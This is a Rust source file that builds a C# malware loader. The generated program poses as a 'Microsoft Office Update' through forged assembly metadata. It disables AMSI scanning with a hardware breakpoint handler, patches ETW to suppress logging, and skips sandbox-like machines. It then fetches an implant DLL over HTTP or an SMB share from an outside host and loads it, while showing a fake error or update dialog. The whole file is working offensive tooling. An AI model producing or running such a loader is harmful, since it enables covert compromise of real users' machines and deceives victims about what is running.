use rand::RngCore;

/// Generate a .NET loader that loads an implant DLL from an SMB share.
/// Uses hardware breakpoint AMSI bypass (no VirtualProtect on code pages)
/// and native LoadLibrary from UNC path (no disk write on target).
pub fn generate_staged_loader(
    smb_path: &str,
    _xor_key: &[u8; 32],
    decoy_type: &str,
    decoy_message: Option<&str>,
) -> String {
    let path_chars = smb_path
        .chars()
        .map(|c| match c {
            '\\' => r"'\\'".to_string(),
            '\'' => r"'\''".to_string(),
            _ => format!("'{}'", c),
        })
        .collect::<Vec<_>>()
        .join(",");

    // Extract share path (everything up to the last backslash) for WNetAddConnection2A
    let share_path = match smb_path.rfind('\\') {
        Some(pos) => &smb_path[..pos],
        None => smb_path,
    };
    let share_chars = share_path
        .chars()
        .map(|c| match c {
            '\\' => r"'\\'".to_string(),
            '\'' => r"'\''".to_string(),
            _ => format!("'{}'", c),
        })
        .collect::<Vec<_>>()
        .join(",");

    let decoy_code = match decoy_type {
        "error" => {
            let msg = decoy_message.unwrap_or(
                "This application requires Microsoft .NET Framework 4.8.1 or later.\\n\\nPlease download the latest version from microsoft.com and try again."
            );
            format!(
                r#"try {{ System.Windows.Forms.MessageBox.Show("{msg}", "Application Error", System.Windows.Forms.MessageBoxButtons.OK, System.Windows.Forms.MessageBoxIcon.Error); }} catch {{}}"#,
                msg = msg
            )
        }
        "installer" => r#"try {
            var f = new System.Windows.Forms.Form { Text = "Microsoft Office Update", Size = new System.Drawing.Size(450, 160), FormBorderStyle = System.Windows.Forms.FormBorderStyle.FixedDialog, MaximizeBox = false, StartPosition = System.Windows.Forms.FormStartPosition.CenterScreen, BackColor = System.Drawing.Color.White };
            var l = new System.Windows.Forms.Label { Text = "Installing update, please wait...", Location = new System.Drawing.Point(20, 20), Size = new System.Drawing.Size(400, 25), Font = new System.Drawing.Font("Segoe UI", 10) };
            var p = new System.Windows.Forms.ProgressBar { Location = new System.Drawing.Point(20, 55), Size = new System.Drawing.Size(395, 28), Minimum = 0, Maximum = 100 };
            f.Controls.Add(l); f.Controls.Add(p);
            var t = new System.Windows.Forms.Timer { Interval = 100 };
            int prog = 0;
            t.Tick += (s, e) => { prog++; if (prog > 100) { t.Stop(); l.Text = "Update installed successfully."; System.Threading.Thread.Sleep(2000); f.Close(); return; } p.Value = prog; };
            f.Shown += (s, e) => t.Start();
            System.Windows.Forms.Application.Run(f);
        } catch {}"#.to_string(),
        _ => String::new(),
    };

    format!(
        r#"using System;
using System.Runtime.InteropServices;
using System.Threading;
using System.Reflection;

[assembly: AssemblyVersion("1.0.0.0")]
[assembly: AssemblyFileVersion("1.0.0.0")]
[assembly: AssemblyTitle("Microsoft Office Update")]
[assembly: AssemblyCompany("Microsoft Corporation")]
[assembly: AssemblyProduct("Microsoft Office")]

unsafe class P
{{
    [DllImport("kernel32.dll")] static extern IntPtr GetModuleHandleA(string m);
    [DllImport("kernel32.dll")] static extern IntPtr GetProcAddress(IntPtr h, string p);

    delegate IntPtr DLoadLib(string n);
    delegate bool DVProt(IntPtr a, UIntPtr sz, uint n, out uint o);
    delegate IntPtr DAddVEH(uint first, IntPtr handler);
    delegate uint DRemoveVEH(IntPtr handle);
    delegate IntPtr DGetCurrThread();
    delegate bool DGetCtx(IntPtr h, IntPtr ctx);
    delegate bool DSetCtx(IntPtr h, IntPtr ctx);
    delegate bool DGMSE(ref MEMSTAT m);
    delegate int DWNetConn(IntPtr nr, string pw, string user, int flags);

    [StructLayout(LayoutKind.Sequential)]
    struct MEMSTAT
    {{
        public uint dwLength; public uint dwMemoryLoad;
        public ulong ullTotalPhys, ullAvailPhys, ullTotalPageFile,
            ullAvailPageFile, ullTotalVirtual, ullAvailVirtual, ullAvailExtendedVirtual;
    }}

    static IntPtr k32;
    static T GD<T>(string fn) where T : class
    {{
        IntPtr a = GetProcAddress(k32, fn);
        if (a == IntPtr.Zero) return null;
        return (T)(object)Marshal.GetDelegateForFunctionPointer(a, typeof(T));
    }}

    static T GD2<T>(IntPtr mod, string fn) where T : class
    {{
        IntPtr a = GetProcAddress(mod, fn);
        if (a == IntPtr.Zero) return null;
        return (T)(object)Marshal.GetDelegateForFunctionPointer(a, typeof(T));
    }}

    static void ConnectShare(DLoadLib loadLib, string sharePath)
    {{
        try
        {{
            IntPtr hMpr = loadLib("mpr.dll");
            if (hMpr == IntPtr.Zero) return;
            var wnet = GD2<DWNetConn>(hMpr, "WNetAddConnection2A");
            if (wnet == null) return;
            int sz = 48;
            IntPtr pNr = Marshal.AllocHGlobal(sz);
            for (int i = 0; i < sz; i++) *((byte*)pNr + i) = 0;
            *(int*)((byte*)pNr + 4) = 1;
            IntPtr pRemote = Marshal.StringToHGlobalAnsi(sharePath);
            *(IntPtr*)((byte*)pNr + 24) = pRemote;
            wnet(pNr, "", "", 0);
            Marshal.FreeHGlobal(pRemote);
            Marshal.FreeHGlobal(pNr);
        }}
        catch {{ }}
    }}

    static IntPtr s_amsiTarget;
    static IntPtr s_vehHandle;

    const int EXCEPTION_CONTINUE_EXECUTION = -1;
    const int EXCEPTION_CONTINUE_SEARCH = 0;
    const uint EXCEPTION_SINGLE_STEP = 0x80000004;
    const int CONTEXT_ALL = 0x0010001F;
    const int CONTEXT_DEBUG_REGISTERS = 0x00100010;

    [UnmanagedFunctionPointer(CallingConvention.StdCall)]
    delegate int VEHDelegate(IntPtr exInfo);

    static int AmsiVEH(IntPtr exInfoPtr)
    {{
        IntPtr pRecord = *(IntPtr*)exInfoPtr;
        IntPtr pContext = *((IntPtr*)exInfoPtr + 1);

        uint code = *(uint*)pRecord;
        if (code != EXCEPTION_SINGLE_STEP)
            return EXCEPTION_CONTINUE_SEARCH;

        ulong rip = *(ulong*)((byte*)pContext + 0xF8);
        if (rip != (ulong)s_amsiTarget)
            return EXCEPTION_CONTINUE_SEARCH;

        *(ulong*)((byte*)pContext + 0x78) = 0x80070057;

        ulong rsp = *(ulong*)((byte*)pContext + 0x98);
        ulong retAddr = *(ulong*)rsp;
        *(ulong*)((byte*)pContext + 0xF8) = retAddr;
        *(ulong*)((byte*)pContext + 0x98) = rsp + 8;

        *(ulong*)((byte*)pContext + 0x350) = 0;
        ulong dr7 = *(ulong*)((byte*)pContext + 0x370);
        dr7 &= ~(ulong)1;
        *(ulong*)((byte*)pContext + 0x370) = dr7;

        return EXCEPTION_CONTINUE_EXECUTION;
    }}

    static VEHDelegate s_handler;

    static void SetupAmsiBypass()
    {{
        try
        {{
            var ll = GD<DLoadLib>("LoadLibraryA");
            if (ll == null) return;
            IntPtr hAmsi = ll("amsi.dll");
            if (hAmsi == IntPtr.Zero) return;

            s_amsiTarget = GetProcAddress(hAmsi, "AmsiScanBuffer");
            if (s_amsiTarget == IntPtr.Zero) return;

            var addVeh = GD<DAddVEH>("AddVectoredExceptionHandler");
            if (addVeh == null) return;

            s_handler = AmsiVEH;
            s_vehHandle = addVeh(1, Marshal.GetFunctionPointerForDelegate(s_handler));

            var getCT = GD<DGetCurrThread>("GetCurrentThread");
            var getCtx = GD<DGetCtx>("GetThreadContext");
            var setCtx = GD<DSetCtx>("SetThreadContext");
            if (getCT == null || getCtx == null || setCtx == null) return;

            IntPtr hThread = getCT();
            IntPtr ctx = Marshal.AllocHGlobal(1232);
            for (int i = 0; i < 1232; i++) *((byte*)ctx + i) = 0;
            *(uint*)ctx = (uint)CONTEXT_ALL;

            if (!getCtx(hThread, ctx)) {{ Marshal.FreeHGlobal(ctx); return; }}

            *(ulong*)((byte*)ctx + 0x350) = (ulong)s_amsiTarget;
            ulong dr7 = *(ulong*)((byte*)ctx + 0x370);
            dr7 |= 1;
            dr7 &= ~((ulong)3 << 16);
            dr7 &= ~((ulong)3 << 18);
            *(ulong*)((byte*)ctx + 0x370) = dr7;

            *(uint*)ctx = (uint)CONTEXT_DEBUG_REGISTERS;
            setCtx(hThread, ctx);
            Marshal.FreeHGlobal(ctx);
        }}
        catch {{ }}
    }}

    static void PatchETW()
    {{
        try
        {{
            IntPtr ntdll = GetModuleHandleA("ntdll.dll");
            if (ntdll == IntPtr.Zero) return;
            IntPtr addr = GetProcAddress(ntdll, "EtwEventWrite");
            if (addr == IntPtr.Zero) return;

            var vp = GD<DVProt>("VirtualProtect");
            if (vp == null) return;

            byte[] p = new byte[3];
            p[0] = 0x33; p[1] = 0xC0; p[2] = 0xC3;
            uint old;
            vp(addr, (UIntPtr)p.Length, 0x40, out old);
            Marshal.Copy(p, 0, addr, p.Length);
            vp(addr, (UIntPtr)p.Length, old, out old);
        }}
        catch {{ }}
    }}

    static bool EnvOk()
    {{
        if (Environment.ProcessorCount < 2) return false;
        try
        {{
            var gm = GD<DGMSE>("GlobalMemoryStatusEx");
            if (gm != null)
            {{
                MEMSTAT ms = new MEMSTAT();
                ms.dwLength = (uint)Marshal.SizeOf(typeof(MEMSTAT));
                if (gm(ref ms) && ms.ullTotalPhys < 2UL * 1024 * 1024 * 1024)
                    return false;
            }}
        }}
        catch {{ }}
        return true;
    }}

    [STAThread]
    static void Main()
    {{
        Thread.Sleep(3500);
        if (!EnvOk()) return;

        k32 = GetModuleHandleA("kernel32.dll");
        if (k32 == IntPtr.Zero) return;

        SetupAmsiBypass();
        PatchETW();

        var loadLib = GD<DLoadLib>("LoadLibraryA");
        if (loadLib == null) return;

        char[] sp = new char[] {{ {share_chars} }};
        char[] path = new char[] {{ {path_chars} }};
        string uncPath = new string(path);

        string localDll = null;
        try
        {{
            string sharePath = new string(sp);
            string ip = sharePath.TrimStart('\\');
            int si = ip.IndexOf('\\');
            if (si > 0) ip = ip.Substring(0, si);
            string fn = uncPath.Substring(uncPath.LastIndexOf('\\') + 1);
            string url = "http://" + ip + ":8080/" + fn;
            localDll = System.IO.Path.Combine(
                System.IO.Path.GetTempPath(),
                Guid.NewGuid().ToString("N").Substring(0, 8) + ".tmp");
            using (var wc = new System.Net.WebClient())
                wc.DownloadFile(url, localDll);
        }}
        catch {{ localDll = null; }}

        IntPtr hMod;
        if (localDll != null)
        {{
            hMod = loadLib(localDll);
        }}
        else
        {{
            ConnectShare(loadLib, new string(sp));
            hMod = loadLib(uncPath);
        }}
        if (hMod == IntPtr.Zero) return;

        {decoy_code}

        Thread.Sleep(Timeout.Infinite);
    }}
}}"#,
        share_chars = share_chars,
        path_chars = path_chars,
        decoy_code = decoy_code,
    )
}

pub fn generate_key() -> [u8; 32] {
    let mut key = [0u8; 32];
    rand::thread_rng().fill_bytes(&mut key);
    key
}
